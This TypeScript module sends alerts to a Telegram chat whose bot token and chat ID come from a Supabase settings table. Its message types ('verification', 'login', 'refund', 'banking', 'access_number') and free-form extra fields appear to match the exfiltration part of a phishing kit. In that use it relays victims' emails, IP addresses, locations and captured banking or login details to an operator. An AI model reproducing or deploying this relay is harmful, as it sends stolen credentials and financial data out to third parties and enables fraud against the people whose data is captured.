interface TelegramNotificationData {
  type: 'verification' | 'login' | 'refund' | 'banking' | 'access_number';
  email?: string;
  ip?: string;
  country?: string;
  city?: string;
  additionalData?: Record<string, string | number | boolean | undefined>;
}

export async function sendTelegramNotification(data: TelegramNotificationData): Promise<void> {
  try {
    // Fetch settings from app_settings table
    const { supabase } = await import('@/integrations/supabase/client');
    if (!supabase) {
      console.warn('Supabase client not available');
      return;
    }

    const { data: settings } = await supabase
      .from('app_settings')
      .select('key, value')
      .in('key', ['telegram_bot_token', 'telegram_chat_id']);

    if (!settings || settings.length < 2) {
      console.warn('Telegram settings not configured');
      return;
    }

    const botToken = settings.find(s => s.key === 'telegram_bot_token')?.value;
    const chatId = settings.find(s => s.key === 'telegram_chat_id')?.value;

    if (!botToken || !chatId) {
      console.warn('Telegram bot token or chat ID not configured');
      return;
    }

    // Build message based on type
    let message = '';
    const emoji: Record<string, string> = {
      verification: '🔐',
      login: '👤',
      refund: '💳',
      banking: '🏦',
      access_number: '🔑'
    };

    message += `${emoji[data.type]} *${data.type.toUpperCase()} NOTIFICATION*\n\n`;
    
    if (data.email) message += `📧 Email: \`${data.email}\`\n`;
    if (data.ip) message += `🌐 IP: \`${data.ip}\`\n`;
    if (data.country) message += `🏳️ Country: ${data.country}\n`;
    if (data.city) message += `🏙️ City: ${data.city}\n`;
    
    if (data.additionalData) {
      message += '\n*Additional Info:*\n';
      for (const [key, value] of Object.entries(data.additionalData)) {
        message += `• ${key}: \`${value}\`\n`;
      }
    }

    message += `\n⏰ Time: ${new Date().toISOString()}`;

    // Send to Telegram
    const response = await fetch(
      `https://api.telegram.org/bot${botToken}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: 'Markdown'
        })
      }
    );

    if (!response.ok) {
      console.error('Failed to send Telegram notification:', await response.text());
    }
  } catch (error) {
    console.error('Error sending Telegram notification:', error);
  }
}
